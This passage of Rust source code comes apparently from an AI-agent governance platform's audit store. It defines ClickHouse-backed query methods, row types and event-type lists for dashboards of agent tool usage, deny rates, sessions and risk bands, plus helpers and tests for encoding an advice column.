    /// `dim_derived_customer`, plus an optional declared `customer_col`).
    ///
    /// Returns a map of `scope_value (the customer dim value) -> deny_rate`
    /// computed over the window of `audit_events`. `deny_rate =
    /// count(outcome = 'blocked') / count(all events)` per customer value —
    /// the SAME canonical deny predicate the posture lane uses (legacy Cedar
    /// `deny` and the R22 MCP fence `blocked` both canonicalize to
    /// `outcome='blocked'`). A customer with zero events in the window is
    /// absent from the map — callers surface `null`.
    ///
    /// **Default impl** returns an empty map so non-ClickHouse backends
    /// (test fakes, the legacy Postgres `DbAuditStore`) compose with the
    /// scopes handler: the deny-rate column just degrades to `null` rather
    /// than a 500.
    async fn query_customer_deny_rates(
        &self,
        _tenant_id: &str,
        _agent_id: &str,
        _window_hours: u32,
        _customer_col: Option<&str>,
    ) -> Result<std::collections::HashMap<String, f32>, AgentumError> {
        Ok(std::collections::HashMap::new())
    }

    /// EV-BE-ENDPOINT-ACTIVITY (Phase 4 Task 4.1) — project-scoped activity
    /// rows for the Endpoint Activity drawer. Each row is one
    /// `endpoint_audit_events` record (one event, one row) with the
    /// drawer-relevant fields surfaced from the JSON `payload` column via
    /// `JSONExtractString` / `JSONExtractUInt`. Filters are applied with
    /// the "empty list = no filter" idiom so the route layer doesn't need
    /// to compose a dynamic SQL string.
    ///
    /// **Page size.** Capped at 200 in the ClickHouse impl as defence in
    /// depth on top of the route's clamp.
    ///
    /// **Ordering.** `ORDER BY occurred_at DESC`, ties broken by `event_id`
    /// (table's `ORDER BY` prefix already groups by tenant + device).
    ///
    /// **Default impl** returns an empty vec so non-ClickHouse stores
    /// (test fakes, the legacy Postgres `DbAuditStore`) compile cleanly
    /// and the Activity drawer renders empty rather than 500-ing.
    async fn query_endpoint_activity(
        &self,
        _filter: &EndpointActivityFilter,
    ) -> Result<Vec<EndpointActivityRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// Task C — observed shell commands for the endpoint "Observed commands"
    /// panel: `decision_emitted` rows of `endpoint_audit_events` scoped to
    /// `(tenant, workspace, project)` [+ agent / device], `ARRAY JOIN`ed over
    /// `kind.detail.sub_actions` and grouped by `(agent_id, action)`, plus an
    /// unanalyzable bucket grouped by `(agent_id, tool, reason)`.
    ///
    /// **Default impl** returns an empty result so non-ClickHouse stores
    /// (test fakes, `DbAuditStore`) render an empty panel rather than 500.
    async fn query_observed_commands(
        &self,
        _filter: &ObservedCommandsFilter,
    ) -> Result<ObservedCommands, AgentumError> {
        Ok(ObservedCommands::default())
    }

    async fn query_for_subject(
        &self,
        tenant_id: &str,
        candidates: &[String],
        limit: u32,
    ) -> Result<Vec<AuditEvent>, AgentumError> {
        use std::collections::HashSet;
        let empty_dim: HashMap<String, String> = HashMap::new();
        let mut seen = HashSet::new();
        let mut out = Vec::new();
        for cand in candidates {
            let rows = self
                .query(
                    Some(tenant_id),
                    None,
                    None,
                    // subject-rights does not filter on event_types.
                    &[],
                    None,
                    None,
                    Some(cand.as_str()),
                    None,
                    None,
                    // subject-rights does not filter on tool.
                    None,
                    &[],
                    // subject-rights is tenant-wide; no scope narrowing.
                    None,
                    None,
                    // subject-rights does not filter on dimensions.
                    &empty_dim,
                    limit,
                    0,
                    // subject-rights default path; widen so DSAR /
                    // breach response surface cross-tenant actions whose
                    // target matched the subject.
                    true,
                    // subject-rights does not filter on facet columns.
                    None,
                    None,
                    // SUC-UI-1a — subject-rights does not filter on the
                    // identity/session pivot columns.
                    None,
                    None,
                    None,
                    None,
                )
                .await?;
            for ev in rows {
                if seen.insert(ev.event_id) {
                    out.push(ev);
                }
            }
        }
        out.sort_by_key(|e| std::cmp::Reverse(e.ts));
        out.truncate(limit as usize);
        Ok(out)
    }

    /// Δ-SESSIONS — aggregate `audit_events` by `session_id` for the
    /// customer-detail Sessions sub-tab.
    ///
    /// Returns a row per `(tenant, agent, project, session_id)` whose
    /// events pass `dim` filters. Empty session_id rows (events without
    /// a session id) are dropped — the customer-detail Sessions tab
    /// has no useful rendering for them.
    ///
    /// Default impl returns an empty Vec so dev/test backends (Postgres
    /// fallback, in-memory mocks) degrade gracefully. Production
    /// (ClickHouse) overrides it with a single aggregation query.
    async fn list_customer_sessions(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _project_id: Option<&str>,
        _dim: &HashMap<String, String>,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
        _limit: u32,
    ) -> Result<Vec<CustomerSessionRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// Δ-TOOLS — aggregate `audit_events` by `tool` for the
    /// customer-detail Tool Usage sub-tab.
    ///
    /// Returns a row per `(tenant, agent, project, tool)` whose events
    /// pass `dim` filters. Empty-tool rows (events without a tool
    /// label, e.g. tenant-wide settings changes) drop via HAVING —
    /// they belong on the Audit tab, not Tool Usage.
    ///
    /// Default impl returns an empty Vec; ClickHouse overrides with a
    /// single GROUP BY query.
    async fn list_customer_tool_usage(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _project_id: Option<&str>,
        _dim: &HashMap<String, String>,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
        _limit: u32,
    ) -> Result<Vec<CustomerToolUsageRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// US-5 (R2) — per-USER analogue of [`AuditStore::list_customer_tool_usage`].
    ///
    /// Same GROUP BY `tool` aggregation, but the WHERE predicate is
    /// `agent_user_id = '<uuid>'` (the caller supplies the ALREADY
    /// alias-reverse-resolved canonical id) instead of the customer `dim_<key>`
    /// filter. Returns a row per tool the user invoked, with the allow-vs-deny
    /// split (`event_count` / `denied_count`), distinct sessions and last-seen.
    ///
    /// The `agent_user_id` is validated with the SAME hex/`-` guard the customer
    /// path applies to `tenant_id`/`agent_id` (a uuid5 is hex + `-`), keeping the
    /// ClickHouse string interpolation injection-safe.
    ///
    /// Default impl returns an empty Vec; ClickHouse overrides with a single
    /// GROUP BY query.
    async fn list_user_tool_usage(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _agent_user_id: &str,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
        _limit: u32,
    ) -> Result<Vec<UserToolUsageRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// US-5 (R2) — the peak-time histogram for one user: 24 buckets, one per
    /// hour-of-day (`toHour(ts)` 0..=23), each the event count for that hour
    /// over the window. Powers the per-user "peak activity" strip.
    ///
    /// `agent_user_id` is validated with the same guard as
    /// [`AuditStore::list_user_tool_usage`]. Default impl returns all-zero.
    async fn user_hourly_histogram(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _agent_user_id: &str,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
    ) -> Result<[u64; 24], AgentumError> {
        Ok([0u64; 24])
    }

    /// US-5 (R3) — majority customer-dimension value per `agent_user_id`.
    ///
    /// One windowed GROUP BY over `audit_events` computing, per user, the most
    /// frequent non-empty value of the tenant/agent-declared customer column
    /// (`customer_col`, a validated `dim_<key>`), so the materialiser can fill
    /// the often-NULL `agent_users.customer_id` from the authoritative audit
    /// plane and unblock the customer→users drilldown. Returns
    /// `agent_user_id -> majority customer value` for the window `[since, now]`.
    ///
    /// US-7d-1 (scoping): `agent_id`-scoped as well as tenant-scoped. The caller
    /// materialises per-agent (it resolves the customer dimension key per agent),
    /// so aggregating across the WHOLE tenant would attribute one agent's users'
    /// customer values into another agent's materialisation. Scope to the agent.
    ///
    /// Default impl returns an empty map (non-ClickHouse backends fill nothing —
    /// forward-only ingest still populates `customer_id`).
    async fn user_majority_customers(
        &self,
        _tenant_id: &str,
        _agent_id: &str,
        _since: DateTime<Utc>,
        _customer_col: &str,
    ) -> Result<HashMap<String, String>, AgentumError> {
        Ok(HashMap::new())
    }

    /// LOG-R3 Fix A — batched projection of the governed customer + end-user
    /// tier onto a page of sessions. Given the `session_id`s of a Sessions
    /// page, returns a map `session_id -> (customer, tier)` computed in ONE
    /// aggregation over `audit_events`
    /// (`argMax(dim_derived_customer, ts)` / `argMax(dim_user_tier, ts)` per
    /// session), excluding sessions with no governed `dim_derived_customer`.
    /// Sessions absent from the map simply have no governed proxy turns.
    ///
    /// Default impl returns an empty map so non-ClickHouse backends (test
    /// fakes, the Postgres `DbAuditStore`) degrade gracefully — the Sessions
    /// view renders without customer/tier rather than 500-ing.
    ///
    /// M3/G14 — `customer_col` selects the ClickHouse customer-dimension column
    /// (`dim_<primary_key>`) declared by the tenant/agent identity model.
    /// `None` preserves the legacy `dim_derived_customer` behaviour. Callers
    /// MUST build the value as an internal-derived `dim_<sanitized>` name — it
    /// is interpolated into SQL and must never be raw caller input.
    async fn session_governed_tiers(
        &self,
        _tenant_id: &str,
        _session_ids: &[String],
        _customer_col: Option<&str>,
    ) -> Result<HashMap<String, SessionGovernedTier>, AgentumError> {
        Ok(HashMap::new())
    }

    /// LOG-R3 Fix B — batched tier lookup for a set of customer values. Given
    /// customer identifiers (matched against `dim_customer_id` OR
    /// `dim_derived_customer`), returns a map `value -> tier` computed via
    /// `argMax(dim_user_tier, ts)` so the Customers tab can render
    /// enterprise/pro/free instead of "unattributed". Values with no governed
    /// tier are absent from the map.
    ///
    /// Default impl returns an empty map (graceful degrade — see
    /// [`AuditStore::session_governed_tiers`]).
    ///
    /// M3/G14 — `customer_col` adds the tenant/agent-declared customer
    /// dimension column (`dim_<primary_key>`) as a match branch, on top of the
    /// legacy `dim_customer_id` / `dim_derived_customer` branches (kept for
    /// back-compat). `None` = legacy branches only. Callers MUST supply an
    /// internal-derived `dim_<sanitized>` name — it is interpolated into SQL.
    async fn customer_governed_tiers(
        &self,
        _tenant_id: &str,
        _values: &[String],
        _customer_col: Option<&str>,
    ) -> Result<HashMap<String, String>, AgentumError> {
        Ok(HashMap::new())
    }

    /// GOVERNED-CAPABILITY-LIFECYCLE Phase 1 — the observed TOOL-CALL rollup
    /// (promote candidates).
    ///
    /// Like [`AuditStore::list_customer_tool_usage`] but the result set is
    /// restricted to the canonical tool-CALL event types
    /// ([`TOOL_CALL_EVENT_TYPES`]) — `llm_tool_call_{observed,allowed,blocked}`
    /// plus the canonical MCP `mcp_tool_call`. This deliberately EXCLUDES:
    ///   * LLM model-name rows (`llm_call` / `llm_end` carry the model in
    ///     `tool`, e.g. `deepseek-chat`),
    ///   * governance / admin verbs (`revision_approve`, `vault_resolve`,
    ///     `mint_api_key`, `agent_schema.install`, …),
    /// so a name that lands here is provably a real tool invocation and is a
    /// legitimate promote candidate. The promote endpoint validates each
    /// requested tool against this exact set, so a governance verb can never
    /// be promoted into `declared_tools`.
    ///
    /// Default impl returns an empty Vec; ClickHouse overrides with a single
    /// GROUP BY query carrying the event-type IN filter.
    async fn list_observed_tool_calls(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _project_id: Option<&str>,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
        _limit: u32,
    ) -> Result<Vec<ObservedToolCallRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// GOV-4 — the workspace-level analogue of [`AuditStore::list_observed_tool_calls`].
    ///
    /// Rolls up the observed tool-CALL set ([`TOOL_CALL_EVENT_TYPES`]) for a
    /// SET of agents in a SINGLE grouped query, returning one row per
    /// `(agent_id, tool)` pair. Powers the workspace drift-summary aggregate
    /// (`GET /workspaces/:ws/declared-tools/drift-summary`), replacing the
    /// client-side per-agent N+1 fan-out. Same tool-CALL event-type restriction
    /// and same `tool != ''` filter as the per-agent variant, so the aggregate
    /// and per-agent candidate derivation stay byte-identical.
    ///
    /// `agent_ids` are the workspace's agent UUIDs (caller-validated,
    /// tenant-scoped). An empty slice returns an empty Vec without querying.
    ///
    /// Default impl returns an empty Vec; ClickHouse overrides with a single
    /// GROUP BY `agent_id, tool` query carrying the event-type IN filter and an
    /// `agent_id IN (...)` list.
    async fn list_observed_tool_calls_grouped(
        &self,
        _tenant_id: &str,
        _agent_ids: &[String],
        _limit_per_agent: u32,
    ) -> Result<Vec<GroupedObservedToolCallRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// GOVERNED-CAPABILITY-LIFECYCLE Phase 4 W13 — the observed MCP-SERVER
    /// rollup (MCP promote candidates).
    ///
    /// The MCP analogue of [`AuditStore::list_observed_tool_calls`]: groups the
    /// agent's tool-CALL audit rows ([`TOOL_CALL_EVENT_TYPES`]) by the W14
    /// `mcp_server_id` column AND `tool`, returning one row per
    /// `(server_id, tool)` with the call / denied / last-seen rollup. Rows whose
    /// `mcp_server_id` is empty (non-MCP events, or MCP rows whose server_id
    /// could not be derived at ingest) are excluded — only real, canonically
    /// identified MCP server calls are admissible promote candidates, so a
    /// wire-form alias or a governance verb can never be promoted into an MCP
    /// grant.
    ///
    /// Default impl returns an empty Vec; ClickHouse overrides with a single
    /// GROUP BY query carrying the event-type IN filter + `mcp_server_id != ''`.
    async fn list_observed_mcp_servers(
        &self,
        _tenant_id: &str,
        _agent_id: Option<&str>,
        _project_id: Option<&str>,
        _from: Option<DateTime<Utc>>,
        _to: Option<DateTime<Utc>>,
        _limit: u32,
    ) -> Result<Vec<ObservedMcpServerRow>, AgentumError> {
        Ok(Vec::new())
    }

    /// Task 0.3 — time-bucketed posture series for the observability trend chart.
    ///
    /// Returns one bucket per `bucket_secs`-wide interval within `[now - window_secs,
    /// now]`, each carrying counts of four event categories:
    ///
    ///   * `deny`  — events where `outcome = 'blocked'` (the canonical denial leaf)
    ///   * `masked`— events where `outcome = 'filtered'`
    ///   * `anom`  — events where `event_type LIKE 'anomaly_%'`
    ///   * `hitl`  — events where `event_type IN ('approval_requested', 'approval_granted',
    ///               'approval_denied')`
    ///   * `ok`    — events where `outcome = 'allowed'` (the canonical clean-allow leaf)
    ///
    /// `workspace_id` and `project_id` are optional scope narrowers; both `None`
    /// returns workspace-wide counts. Both are caller-owned `String`s (already
    /// validated UUID text from the route layer) to avoid lifetime coupling with
    /// the trait object.
    ///
    /// **Default impl** returns an empty `Vec` so non-ClickHouse stores (test
    /// fakes, `DbAuditStore`) compile cleanly and the frontend renders an empty
    /// chart rather than a 500.
    async fn posture_series(
        &self,
        _tenant_id: &str,
        _workspace_id: Option<&str>,
        _project_id: Option<&str>,
        _window_secs: u64,
        _bucket_secs: u64,
    ) -> Result<Vec<PostureSeriesBucket>, AgentumError> {
        Ok(Vec::new())
    }

    /// Task 1.2 — worst-band-wins risk roll-up for the observability page.
    ///
    /// Queries `audit_events` for the given `(tenant_id, scope, entity_id)`
    /// triple over the past `window`, groups by the scope's child column
    /// (e.g. `project_id` when `scope = Workspace`), and reduces each child
    /// to a `RiskBand` via four signal axes: Shield health, alert firings,
    /// anomaly events, and HITL wait times.
    ///
    /// **Default impl** returns an empty result so non-ClickHouse stores
    /// (test fakes, `DbAuditStore`) compile cleanly and pages render an
    /// empty risk header rather than 500-ing.
    async fn query_risk_aggregates(
        &self,
        _filter: RiskAggregateFilter,
    ) -> Result<RiskAggregateResult, AgentumError> {
        Ok(RiskAggregateResult {
            overall_band: RiskBand::Ok,
            overall_counts: RiskSignalCounts::default(),
            children: Vec::new(),
        })
    }
}

/// Aggregated session row for the customer-detail Sessions sub-tab.
/// One per `(tenant, agent, project, session_id)`. Derived directly from
/// `audit_events` — no Scylla round-trip and no per-session row in
/// Postgres needed.
#[derive(Debug, Clone, serde::Serialize)]
pub struct CustomerSessionRow {
    pub session_id: String,
    pub first_seen_at: DateTime<Utc>,
    pub last_seen_at: DateTime<Utc>,
    pub event_count: u64,
    pub denied_count: u64,
    /// Distinct `tool` values touched by this session. Capped at 16
    /// inside the SQL so a runaway session can't blow up the wire
    /// payload; the FE renders the first few and a "+N more" pill.
    pub tools: Vec<String>,
}

/// LOG-R3d — a distinct value of a `dim_<key>` column read straight from
/// the audit plane, with its first/last-seen window and event count. Powers
/// the Customers-view fallback for declared customer dimensions the
/// single-`scoping_dimension` populator never materialises into the
/// `scope_index` (notably `derived_customer`). See
/// [`AuditStore::distinct_dim_values`].
#[derive(Debug, Clone, serde::Serialize)]
pub struct DistinctDimValue {
    pub value: String,
    pub first_seen: DateTime<Utc>,
    pub last_seen: DateTime<Utc>,
    pub event_count: i64,
}

/// LOG-R3 Fix A — the governed customer + end-user tier for a single
/// session, projected from the ClickHouse audit plane
/// (`dim_derived_customer` / `dim_user_tier`) onto the Postgres-backed
/// Sessions view. Either field may be empty when a session has no governed
/// proxy turns.
#[derive(Debug, Clone, serde::Serialize)]
pub struct SessionGovernedTier {
    pub customer: String,
    pub tier: String,
}

/// Per-tool aggregation for the customer-detail Tool Usage sub-tab.
/// One row per `(tenant, agent, project, tool)` filtered by `dim`.
#[derive(Debug, Clone, serde::Serialize)]
pub struct CustomerToolUsageRow {
    pub tool: String,
    pub event_count: u64,
    pub denied_count: u64,
    pub distinct_sessions: u64,
    pub last_seen_at: DateTime<Utc>,
}

/// US-5 (R2) — per-tool aggregation for the per-USER activity drawer. Same
/// shape as [`CustomerToolUsageRow`], but the result set is scoped to a single
/// `agent_user_id` instead of a customer-dimension filter. `event_count` vs
/// `denied_count` is the allow-vs-deny split per tool; `distinct_sessions` +
/// `last_seen_at` give the "used in N sessions, last at T" facets. Powers
/// `GET /workspaces/:ws/projects/:p/users/:user_id/tool-usage`.
#[derive(Debug, Clone, serde::Serialize)]
pub struct UserToolUsageRow {
    pub tool: String,
    pub event_count: u64,
    pub denied_count: u64,
    pub distinct_sessions: u64,
    pub last_seen_at: DateTime<Utc>,
}

/// Canonical tool-CALL event types — the ONLY event types that represent a
/// real LLM/MCP tool invocation and are therefore legitimate promote
/// candidates for [`AuditStore::list_observed_tool_calls`].
///
/// `llm_tool_call_{observed,allowed,blocked}` are the LLM-proxy tool-call
/// verdicts (R22/PDP); `mcp_tool_call` is the canonical MCP plane tool call
/// (the `tool` column carries the wire-form tool name). Excluding everything
/// else keeps model names (`llm_call`/`llm_end` rows) and governance verbs
/// (`revision_approve`, `vault_resolve`, …) out of the candidate set — they
/// can never be promoted into `declared_tools`.
pub const TOOL_CALL_EVENT_TYPES: &[&str] = &[
    "llm_tool_call_observed",
    "llm_tool_call_allowed",
    "llm_tool_call_blocked",
    "mcp_tool_call",
];

/// TELEM-1 — the VERDICT subset of [`TOOL_CALL_EVENT_TYPES`]: one row per
/// tool-call DECISION, for aggregations that count allows vs denies.
///
/// `llm_tool_call_observed` is deliberately EXCLUDED. The R22 plane emits TWO rows
/// per tool call — an observation and a verdict — and the observation ALWAYS
/// stamps `outcome = 'allowed'` even when the tool was blocked. Counting it
/// alongside the verdict gives every block a phantom allow, so a tool blocked on
/// 100% of calls renders as 50% allowed.
///
/// Verified against live data before excluding it: ZERO tools have observation
/// rows without a matching verdict row, so no tool disappears from an inventory
/// built on this set.
pub const TOOL_CALL_DECISION_EVENT_TYPES: &[&str] = &[
    "llm_tool_call_allowed",
    "llm_tool_call_blocked",
    "mcp_tool_call",
];

/// A single observed tool-CALL candidate for the promote loop, returned by
/// [`AuditStore::list_observed_tool_calls`]. One row per distinct `tool` whose
/// events are in [`TOOL_CALL_EVENT_TYPES`].
#[derive(Debug, Clone, serde::Serialize)]
pub struct ObservedToolCallRow {
    pub tool: String,
    pub event_count: u64,
    pub denied_count: u64,
    pub distinct_sessions: u64,
    pub last_seen_at: DateTime<Utc>,
}

/// GOV-4 — one observed tool-CALL candidate for the WORKSPACE drift-summary
/// aggregate, returned by [`AuditStore::list_observed_tool_calls_grouped`]. The
/// per-agent analogue is [`ObservedToolCallRow`]; this carries the owning
/// `agent_id` so the handler can bucket the flat result set back into a
/// per-agent roll-up without a per-agent round-trip.
#[derive(Debug, Clone, serde::Serialize)]
pub struct GroupedObservedToolCallRow {
    /// The agent this candidate belongs to (audit `agent_id` column).
    pub agent_id: String,
    pub tool: String,
    pub event_count: u64,
    pub denied_count: u64,
    pub distinct_sessions: u64,
    pub last_seen_at: DateTime<Utc>,
}

/// GOVERNED-CAPABILITY-LIFECYCLE Phase 4 W13 — one observed MCP server/tool
/// candidate for the MCP drift/promote loop, returned by
/// [`AuditStore::list_observed_mcp_servers`]. One row per distinct
/// `(mcp_server_id, tool)` pair whose events are in [`TOOL_CALL_EVENT_TYPES`]
/// AND carry a non-empty `mcp_server_id` (W14 column). The MCP analogue of
/// [`ObservedToolCallRow`]: same call/denied/last-seen rollup, but keyed by the
/// canonical server id so the promote endpoint can grant per-server access.
#[derive(Debug, Clone, serde::Serialize)]
pub struct ObservedMcpServerRow {
    /// Canonical MCP server id (the W14 `mcp_server_id` audit column).
    pub server_id: String,
    /// Wire-form tool name observed on this server.
    pub tool: String,
    pub call_count: u64,
    pub denied_count: u64,
    pub last_seen_at: DateTime<Utc>,
}

/// One time-bucket in the posture trend series returned by
/// [`AuditStore::posture_series`].
///
/// Per-lane `sumIf(...)` projection shared by [`AuditStore::posture_series`].
///
/// Enforcement-truth classification (2026-06-20 console truth-bug fix;
/// F-14 canonical-vocabulary update):
///
/// - `deny`: a governance denial — `outcome='blocked'`. Post-F-14 BOTH the
///   legacy Cedar `deny` and the R22 MCP fence `blocked` canonicalize to
///   `blocked` at the write chokepoint, so this lane matches the single
///   canonical value. Folding it into `ok` made the Overview trend hide the
///   primary enforcement plane on this deployment.
/// - `masked`: a PII/DLP masked turn (`outcome='filtered'`). NOT a clean allow —
///   it gets its own lane so the trend can surface masking activity instead of
///   painting it green.
/// - `anom`: `event_type LIKE 'anomaly_%'`.
/// - `hitl`: approval-lifecycle events.
/// - `ok`: the genuine clean-allow complement — `outcome='allowed'`, NOT an
///   anomaly_* event, NOT a HITL approval event. Post-F-14 the clean lane keys
///   on the canonical `allowed` rather than "everything that is not
///   deny/filtered", so observe/hold/error/alert rows no longer paint green.
///
/// Column order MUST match the `SeriesRow` decode struct in `posture_series`.
const POSTURE_LANE_SELECT: &str = "\
sumIf(1, outcome = 'blocked') AS deny, \
sumIf(1, outcome IN ('filtered')) AS masked, \
sumIf(1, startsWith(event_type, 'anomaly_')) AS anom, \
sumIf(1, event_type IN ('approval_requested','approval_granted','approval_denied')) AS hitl, \
sumIf(1, outcome = 'allowed' \
         AND NOT startsWith(event_type, 'anomaly_') \
         AND event_type NOT IN ('approval_requested','approval_granted','approval_denied')) AS ok";

/// `ts` is an RFC 3339 string (the bucket's open boundary, e.g.
/// `"2026-06-05T12:00:00Z"`). The five count fields are unsigned 64-bit
/// integers; a bucket with zero events of a given category carries `0`, never
/// `null`.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct PostureSeriesBucket {
    /// RFC 3339 timestamp of the bucket's start (open boundary).
    pub ts: String,
    /// Governance denials: `outcome = 'blocked'` (the canonical leaf — legacy
    /// Cedar `deny` and R22 MCP-fence `blocked` both canonicalize to it). An
    /// R22 fence block IS an enforcement denial.
    pub deny: u64,
    /// PII/DLP masked turns: `outcome = 'filtered'`. A distinct lane — masking
    /// is enforcement activity, not a clean allow.
    pub masked: u64,
    /// Events with `event_type LIKE 'anomaly_%'`.
    pub anom: u64,
    /// Events with `event_type IN ('approval_requested', 'approval_granted',
    /// 'approval_denied')`.
    pub hitl: u64,
    /// Clean allows: the complement of deny + masked + anom + hitl.
    pub ok: u64,
}

/// Task 1.2 — worst-band-wins risk band enum.
///
/// Ordered: Critical > High > Medium > Ok. Used across all four signal axes
/// (Shield health, alert firings, anomaly events, HITL wait times).
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum RiskBand {
    Critical,
    High,
    Medium,
    Ok,
}

impl RiskBand {
    /// Worst-band-wins merge: returns the more severe of two bands.
    pub fn max(self, other: Self) -> Self {
        use RiskBand::*;
        match (self, other) {
            (Critical, _) | (_, Critical) => Critical,
            (High, _) | (_, High) => High,
            (Medium, _) | (_, Medium) => Medium,
            _ => Ok,
        }
    }
}

/// Task 1.2 — scope level for a risk aggregate query.
///
/// Determines which column is the "group-by" child axis:
/// Tenant → workspace_id, Workspace → project_id, Project → fleet_id, Fleet → device_id.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum RiskScope {
    Tenant,
    Workspace,
    Project,
    Fleet,
}

impl RiskScope {
    /// Human-readable label for child entities at this scope level.
    pub fn child_kind(self) -> &'static str {
        match self {
            RiskScope::Tenant => "workspace",
            RiskScope::Workspace => "project",
            RiskScope::Project => "endpoint",
            RiskScope::Fleet => "device",
        }
    }
}

/// Task 1.2 — filter shape for [`AuditStore::query_risk_aggregates`].
#[derive(Debug, Clone)]
pub struct RiskAggregateFilter {
    pub tenant_id: Uuid,
    pub scope: RiskScope,
    pub parent_id: Option<Uuid>,
    pub since: chrono::DateTime<chrono::Utc>,
    pub until: chrono::DateTime<chrono::Utc>,
    /// Project kind for `RiskScope::Project` rollups. Determines whether to
    /// query `audit_events` (`Agent`) or `endpoint_audit_events` (`Endpoint`).
    /// `None` is treated as `Agent` (backward-compatible default).
    pub project_kind: Option<agentum_core::models::project::ProjectKind>,
}

/// Task 1.2 — per-child signal counts returned by the risk aggregate query.
#[derive(Default, Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct RiskSignalCounts {
    pub shield_broken: u64,
    pub shield_quiet: u64,
    pub alerts_critical: u64,
    pub alerts_high: u64,
    pub anomaly_new_capability: u64,
    pub hitl_waiting_long: u64,
}

/// Task 1.2 — one child entity in the risk aggregate result.
#[derive(Debug, Clone, serde::Serialize)]
pub struct RiskChildAgg {
    pub entity_id: Uuid,
    /// Human-readable kind label (e.g. "workspace", "project", "device").
    pub name: String,
    pub band: RiskBand,
    pub signals: RiskSignalCounts,
}

/// Task 1.2 — full result of a risk aggregate query for a given scope entity.
#[derive(Debug, Clone, serde::Serialize)]
pub struct RiskAggregateResult {
    /// Worst band across all children (and direct signals).
    pub overall_band: RiskBand,
    /// Sum of all children's signal counts.
    pub overall_counts: RiskSignalCounts,
    /// Per-child aggregates, sorted worst-band-first then by tiebreaker.
    pub children: Vec<RiskChildAgg>,
}

/// Routing decision for [`AuditStore::query_risk_aggregates`], keyed on
/// `(RiskScope, ProjectKind)`. Cloud-plane scopes and agent-mode projects
/// query `audit_events`; endpoint-mode projects and fleets query
/// `endpoint_audit_events`.
enum RiskQueryRoute {
    /// `audit_events` GROUP BY the scope-appropriate column (existing path).
    Cloud,
    /// `endpoint_audit_events` GROUP BY `fleet_id` WHERE `project_id = ?`.
    EndpointProject,
    /// `endpoint_audit_events` GROUP BY `device_id` WHERE `fleet_id = ?`.
    EndpointFleet,
}

/// SQL-backed audit store (SQLite or PostgreSQL). Used in dev and single-node deployments.
pub struct DbAuditStore {
    pool: sqlx::AnyPool,
}

impl DbAuditStore {
    pub fn new(pool: sqlx::AnyPool) -> Self {
        Self { pool }
    }
}

/// Read-side counterpart for `advice` column encoding.
///
/// Decision audit rows now store `advice` as a JSON-encoded array string
/// (e.g. `["require_hitl:approvals=2,timeout=600"]`). Older rows
/// or rows written by the legacy comma-join path may carry a single bare
/// string. Decode logic:
///
///   1. Empty string → empty Vec.
///   2. Looks like JSON (`starts_with('[')`) → parse as JSON array. On
///      parse failure, fall back to wrapping the raw string in a
///      single-element Vec — never lose data.
///   3. Otherwise → split on `,` (legacy format). Each element becomes a
///      separate `String`. This branch only fires on rows written before
///      the JSON migration; new rows always take the JSON path.
pub(crate) fn decode_advice_column(raw: &str) -> Vec<String> {
    if raw.is_empty() {
        return Vec::new();
    }
    if raw.starts_with('[') {
        if let Ok(parsed) = serde_json::from_str::<Vec<String>>(raw) {
            return parsed;
        }
        // Looked like JSON but didn't parse — preserve the raw payload as
        // a single element so an auditor still sees the original text.
        return vec![raw.to_string()];
    }
    // Legacy comma-joined format.
    raw.split(',').map(|s| s.to_string()).collect()
}

/// Write-side counterpart for `advice` column encoding.
///
/// Symmetric with `decode_advice_column`. Single source of truth for the
/// "how do we serialize a Vec<String> of advice into a single column"
/// contract, so every storage backend (Postgres, SQLite, ClickHouse)
/// writes the same shape and `decode_advice_column` round-trips it.
///
/// Semantics:
///   - Empty input → empty string. Cheap to check downstream
///     (`is_empty()` filter) and avoids allocating `"[]"` per audit row.
///   - Non-empty → `serde_json::to_string(&Vec<String>)`. This is
///     **infallible** on `&[String]` — every `String` is valid UTF-8
///     and JSON-safe, so `to_string` cannot return Err in practice.
///     The `unwrap_or_else` fallback documented below would only fire
///     if a future refactor swapped the input to a type with custom
///     `Serialize` impls that can fail; in that case we'd write empty
///     string (decodes back to empty Vec) rather than dropping the
///     entire audit row. Fail-SAFE for audit storage, where losing a
///     decision's advice context is preferable to losing the whole
///     record of the decision.
pub(crate) fn encode_advice_column(advice: &[String]) -> String {
    if advice.is_empty() {
        return String::new();
    }
    // Infallible for &[String]; see fn-level doc-comment.
    serde_json::to_string(advice).unwrap_or_default()
}

#[cfg(test)]
mod advice_encoding_tests {
    use super::{decode_advice_column, encode_advice_column};

    #[test]
    fn empty_string_decodes_to_empty_vec() {
        assert_eq!(decode_advice_column(""), Vec::<String>::new());
    }

    #[test]
    fn json_array_with_internal_comma_round_trips() {
        let original = vec!["require_hitl:approvals=2,timeout=600".to_string()];
        let encoded = serde_json::to_string(&original).unwrap();
        let decoded = decode_advice_column(&encoded);
        assert_eq!(decoded, original, "internal commas must survive round-trip");
    }

    #[test]
    fn legacy_comma_joined_still_readable() {
        // Older audit rows with the comma-join encoding stay readable
        // for backwards compatibility — auditors won't lose history.
        assert_eq!(
            decode_advice_column("a,b,c"),
            vec!["a".to_string(), "b".to_string(), "c".to_string()]
        );
    }

    #[test]
    fn malformed_json_falls_back_to_single_element() {
        // If a row was somehow corrupted (e.g. partial JSON), preserve the
        // raw payload rather than dropping it on the floor.
        let raw = "[\"unclosed";
